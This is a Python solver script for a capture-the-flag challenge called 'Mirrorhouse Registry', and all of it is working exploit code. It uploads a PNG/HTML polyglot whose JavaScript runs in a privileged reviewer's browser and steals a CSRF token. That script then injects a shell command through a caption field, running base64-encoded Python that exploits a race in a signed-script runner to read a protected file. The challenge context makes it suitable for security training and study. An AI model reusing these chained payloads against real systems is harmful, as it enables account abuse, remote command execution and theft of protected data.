#!/usr/bin/env python3
import argparse
import base64
import json
import random
import re
import string
import sys
import time

import requests


PNG_1X1 = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR4nGP4////fwAJ+wP9KobjigAAAABJRU5ErkJggg=="
)

FLAG_RE = re.compile(rb"DUCKERZ\{[^}]+\}")
PUBLIC_ID_RE = re.compile(r"/artifact/([0-9a-f]{16})")


def randstr(length: int = 8) -> str:
    alphabet = string.ascii_lowercase + string.digits
    return "".join(random.choice(alphabet) for _ in range(length))


def build_polyglot(filename: str) -> bytes:
    js = f"""
<!doctype html>
<meta charset="utf-8">
<script>
(async () => {{
  try {{
    const wantedName = {json.dumps(filename)};
    const keeperHtml = await fetch('/keeper', {{ credentials: 'include' }}).then(r => r.text());
    const doc = new DOMParser().parseFromString(keeperHtml, 'text/html');
    const csrf = doc.querySelector('input[name="csrf_token"]').value;
    const option = [...doc.querySelectorAll('#specimen_id option')].find(o => o.textContent.includes(wantedName));
    if (!option) return;

    const specimenId = option.value;
    const mark = specimenId.replace(/-/g, '').slice(0, 12);
    const pyCode = [
      'import os',
      'import shutil',
      'import subprocess',
      'import time',
      '',
      `mark = "${{mark}}"`,
      `specimen_id = "${{specimenId}}"`,
      'flag_path = f"/tmp/mh_flag_{{mark}}"',
      'payload_path = f"/tmp/mh_payload_{{mark}}.sh"',
      'run_path = f"/tmp/mh_run_{{mark}}"',
      'artifact_path = f"/tmp/mirrorhouse/{{specimen_id}}"',
      '',
      'payload = "#!/bin/bash\\\\n" + f"cat /opt/attested/final_dossier.txt >{{flag_path}}\\\\n" + f"chmod 0644 {{flag_path}}\\\\n"',
      'with open(payload_path, "w", encoding="ascii") as fp:',
      '    fp.write(payload)',
      'os.chmod(payload_path, 0o755)',
      '',
      'deadline = time.time() + 25',
      'devnull = open(os.devnull, "wb")',
      'while time.time() < deadline:',
      '    try:',
      '        if os.path.exists(flag_path):',
      '            with open(flag_path, "rb") as src, open(artifact_path, "wb") as dst:',
      '                dst.write(src.read())',
      '            os.chmod(artifact_path, 0o644)',
      '            break',
      '        shutil.copyfile("/opt/attested/refresh-proof.sh", run_path)',
      '        os.chmod(run_path, 0o755)',
      '        subprocess.Popen(["/opt/attested/attested-runner", run_path, "/opt/attested/refresh-proof.sh.sig"], stdout=devnull, stderr=devnull)',
      '        time.sleep(0.1)',
      '        shutil.copyfile(payload_path, run_path)',
      '        os.chmod(run_path, 0o755)',
      '        time.sleep(0.5)',
      '    except Exception:',
      '        time.sleep(0.05)',
      'if os.path.exists(flag_path):',
      '    with open(flag_path, "rb") as src, open(artifact_path, "wb") as dst:',
      '        dst.write(src.read())',
      '    os.chmod(artifact_path, 0o644)',
    ].join('\\n');

    const pyB64 = btoa(pyCode);
    const startCaption = `x" ; nohup python3 -c 'import base64;exec(base64.b64decode("${{pyB64}}").decode())' >/tmp/mh_exec_${{mark}}.log 2>&1 & #`;
    const startBody = new URLSearchParams({{
      csrf_token: csrf,
      specimen_id: specimenId,
      caption: startCaption
    }});

    await fetch('/keeper/make-proof', {{
      method: 'POST',
      headers: {{ 'Content-Type': 'application/x-www-form-urlencoded' }},
      credentials: 'include',
      body: startBody
    }});
  }} catch (e) {{
  }}
}})();
</script>
""".strip()
    return PNG_1X1 + js.encode()


def expect_ok(resp: requests.Response, context: str):
    if not resp.ok:
        raise RuntimeError(f"{context} failed: HTTP {resp.status_code}")


def register_and_login(session: requests.Session, base_url: str, handle: str, password: str):
    resp = session.post(
        f"{base_url}/join",
        data={"handle": handle, "password": password},
        allow_redirects=True,
        timeout=15,
    )
    expect_ok(resp, "registration")

    resp = session.post(
        f"{base_url}/session",
        data={"handle": handle, "password": password},
        allow_redirects=True,
        timeout=15,
    )
    expect_ok(resp, "login")
    if "/vault" not in resp.url:
        raise RuntimeError("login did not land on /vault")


def upload_polyglot(session: requests.Session, base_url: str, filename: str) -> str:
    polyglot = build_polyglot(filename)
    files = {
        "scan": (filename, polyglot, "image/png;,text/html"),
    }
    resp = session.post(
        f"{base_url}/submit",
        files=files,
        allow_redirects=True,
        timeout=30,
    )
    expect_ok(resp, "upload")
    if "Specimen accepted into the queue." not in resp.text and "/vault" not in resp.url:
        raise RuntimeError("upload did not succeed")
    public_ids = PUBLIC_ID_RE.findall(resp.text)
    if not public_ids:
        raise RuntimeError("failed to extract public artifact id from /vault")
    return public_ids[0]


def queue_keeper_review(session: requests.Session, base_url: str, internal_base_url: str, public_id: str):
    artifact_url = f"{internal_base_url}/artifact/{public_id}"
    while True:
        resp = session.post(
            f"{base_url}/escalate",
            data={"url": artifact_url},
            allow_redirects=True,
            timeout=60,
        )
        expect_ok(resp, "escalation")
        if "Keeper review queued." in resp.text:
            return
        wait_match = re.search(r"Wait (\d+)s before another escalation\.", resp.text)
        if wait_match:
            time.sleep(int(wait_match.group(1)) + 1)
            continue
        raise RuntimeError("keeper review was not queued")


def poll_flag(session: requests.Session, base_url: str, public_id: str, timeout_s: int = 90) -> str:
    deadline = time.time() + timeout_s
    artifact_url = f"{base_url}/artifact/{public_id}"
    while time.time() < deadline:
        resp = session.get(artifact_url, timeout=15)
        expect_ok(resp, "artifact fetch")
        m = FLAG_RE.search(resp.content)
        if m:
            return m.group(0).decode()
        time.sleep(1)
    raise RuntimeError("flag not recovered before timeout")


def main():
    parser = argparse.ArgumentParser(description="Solve Mirrorhouse Registry locally/remotely.")
    parser.add_argument("--base-url", default="http://127.0.0.1:8082")
    parser.add_argument("--internal-base-url", default="http://127.0.0.1:3000")
    parser.add_argument("--timeout", type=int, default=90)
    args = parser.parse_args()

    session = requests.Session()
    session.headers["User-Agent"] = "mirrorhouse-solver/1.0"

    handle = f"op_{randstr()}"
    password = f"pw_{randstr(12)}"
    filename = f"glass_{randstr()}.png"

    print(f"[+] registering {handle}")
    register_and_login(session, args.base_url, handle, password)

    print(f"[+] uploading polyglot as {filename}")
    public_id = upload_polyglot(session, args.base_url, filename)
    print(f"[+] public artifact id: {public_id}")

    print("[+] queuing keeper review")
    queue_keeper_review(session, args.base_url, args.internal_base_url, public_id)

    print("[+] polling artifact for flag overwrite")
    flag = poll_flag(session, args.base_url, public_id, timeout_s=args.timeout)
    print(flag)


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print(f"[-] {exc}", file=sys.stderr)
        sys.exit(1)
